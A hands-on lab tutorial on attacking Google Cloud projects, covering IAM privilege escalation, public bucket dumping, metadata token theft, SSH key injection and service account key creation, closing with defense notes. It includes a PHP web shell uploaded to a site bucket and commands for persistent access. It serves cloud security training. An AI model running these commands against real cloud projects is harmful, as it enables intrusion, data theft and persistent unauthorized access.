# GCP Cloud Hacking — Lab

## Overview

Google Cloud Platform (GCP) has its own unique attack surface: IAM, Cloud Storage, Cloud Functions, Compute Engine metadata, and more. All labs against your **own GCP project** (use the free tier).

---

## 1. GCP Enumeration

### Install and authenticate

```bash
# Install gcloud CLI
curl https://sdk.cloud.google.com | bash
exec -l $SHELL
gcloud init

# List projects
gcloud projects list

# Set current project
gcloud config set project PROJECT_ID
```

### Enumerate resources

```bash
# Compute Engine
gcloud compute instances list

# Cloud Storage
gsutil ls
gsutil ls gs://BUCKET_NAME

# Cloud Functions
gcloud functions list

# Cloud SQL
gcloud sql instances list

# Kubernetes
gcloud container clusters list

# IAM
gcloud iam service-accounts list
```

---

## 2. GCP IAM Privilege Escalation

### Check your roles

```bash
# Get current IAM policy
gcloud projects get-iam-policy PROJECT_ID --format json

# Filter for your account
gcloud projects get-iam-policy PROJECT_ID \
  --flatten="bindings[].members[]" \
  --format="table(bindings.role)" \
  --filter="bindings.members:YOUR_EMAIL"
```

### Escalation paths

```bash
# If you have iam.serviceAccounts.actAs on a service account:
# Impersonate that SA
gcloud auth configure-docker
gcloud auth print-access-token --impersonate-service-account SA@PROJECT.iam.gserviceaccount.com

# If you have iam.roles.update on a custom role:
# Add yourself to a higher-privilege role
gcloud iam roles update ROLE_NAME \
  --project PROJECT_ID \
  --add-permissions=resourcemanager.projects.iam.setIamPolicy

# If you have deploymentmanager.deployments.create:
# Create a deployment with a privileged service account
```

---

## 3. GCP Storage Bucket Abuse

### Find open buckets

```bash
# List buckets
gsutil ls

# Check bucket permissions
gsutil iam get gs://BUCKET_NAME

# Check for public/anonymous access
gsutil iam get gs://BUCKET_NAME | grep -i "allUsers\|allAuthenticatedUsers"

# If public, read all data
gsutil ls -r gs://BUCKET_NAME
gsutil cp -r gs://BUCKET_NAME ./local-dump/

# Enumerate common bucket names (if you don't have listing access)
for name in project project-backup project-dev project-logs; do
    gsutil ls gs://$name 2>/dev/null && echo "FOUND: $name"
done
```

### Upload to a writable bucket

```bash
# If you can write to a bucket
echo "malicious content" > test.txt
gsutil cp test.txt gs://BUCKET_NAME/

# If the bucket is used for a website:
# Upload a web shell
echo '<?php system($_GET["c"]); ?>' > shell.php
gsutil cp shell.php gs://BUCKET_NAME/
```

---

## 4. Compute Engine Metadata Attack

GCP metadata (169.254.169.254) provides instance service account tokens.

```bash
# Basic metadata
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/

# Service account tokens
curl -H "Metadata-Flavor: Google" \
  http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token

# Recursive metadata dump
curl -H "Metadata-Flavor: Google" \
  http://169.254.169.254/computeMetadata/v1/instance/?recursive=true
```

### SSH key injection via metadata

```bash
# If you have compute.instances.setMetadata on an instance:
# Inject an SSH key for persistent access

# Generate a key
ssh-keygen -t rsa -f gcp_ssh_key -N "" -q

# Add to instance metadata
gcloud compute instances add-metadata INSTANCE_NAME \
  --metadata ssh-keys="USERNAME:$(cat gcp_ssh_key.pub)"
```

---

## 5. Cloud Functions Abuse

```bash
# List functions
gcloud functions list

# Get function source code (if you have permissions)
gcloud functions describe FUNCTION_NAME --format="value(entryPoint)"

# If HTTP-triggered, invoke it
curl https://REGION-PROJECT.cloudfunctions.net/FUNCTION_NAME

# Check function's service account
gcloud functions describe FUNCTION_NAME --format="value(serviceAccountEmail)"

# If you can update the function:
# Modify it to use its Service Account's permissions
```

---

## 6. GCP Service Account Key Abuse

```bash
# List keys for a service account
gcloud iam service-accounts keys list \
  --iam-account SA@PROJECT.iam.gserviceaccount.com

# Create a new key (if you have iam.serviceAccountKeys.create)
gcloud iam service-accounts keys create sa-key.json \
  --iam-account SA@PROJECT.iam.gserviceaccount.com

# Use the key to authenticate
gcloud auth activate-service-account --key-file=sa-key.json
# Now you have all the SA's permissions
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# GCP security lab — run against your own project

echo "========================================="
echo "GCP Security Lab"
echo "========================================="

# 1. Check authentication
echo ""
echo "[1] Checking gcloud auth..."
gcloud auth list 2>/dev/null | head -5

# 2. Project info
echo ""
echo "[2] Current project:"
gcloud config get-value project 2>/dev/null

# 3. Resources
echo ""
echo "[3] Compute instances:"
gcloud compute instances list --format="table(name,zone,status)" 2>/dev/null

echo ""
echo "[4] Storage buckets:"
gsutil ls 2>/dev/null

echo ""
echo "[5] Cloud Functions:"
gcloud functions list --format="table(name,status)" 2>/dev/null

echo ""
echo "[6] Service accounts:"
gcloud iam service-accounts list --format="table(email,displayName)" 2>/dev/null

# 7. IAM bindings
echo ""
echo "[7] Your IAM roles:"
gcloud projects get-iam-policy $(gcloud config get-value project 2>/dev/null) \
  --flatten="bindings[].members[]" \
  --format="table(bindings.role)" \
  --filter="bindings.members:$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null)" 2>/dev/null | head -15

echo ""
echo "[8] Public buckets:"
for bucket in $(gsutil ls 2>/dev/null); do
    gsutil iam get $bucket 2>/dev/null | grep -q "allUsers" && echo "  PUBLIC: $bucket"
done

echo ""
echo "[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `gcloud` / `gsutil` | GCP CLI tools |
| `GCP-IAM-PrivEsc` | IAM privilege escalation scanner |
| `GCPwn` | GCP exploitation framework |
| `ScoutSuite` | Cloud security auditing (GCP included) |
| `CloudSploit` | Cloud misconfiguration scanning |

---

## Defense Notes

- **Use Workload Identity** instead of service account keys — no keys to leak
- **Bucket uniform access** — disable ACLs, use IAM only
- **VPC Service Controls** — prevent data exfiltration from VPC
- **Organization policies** — enforce constraints across all projects
- **Audit logs** — enable Data Access logs for all services
- **IAM Recommender** — identify unused/over-permissioned roles
- After this lab: run `gcloud projects get-iam-policy` on your own project and review every binding
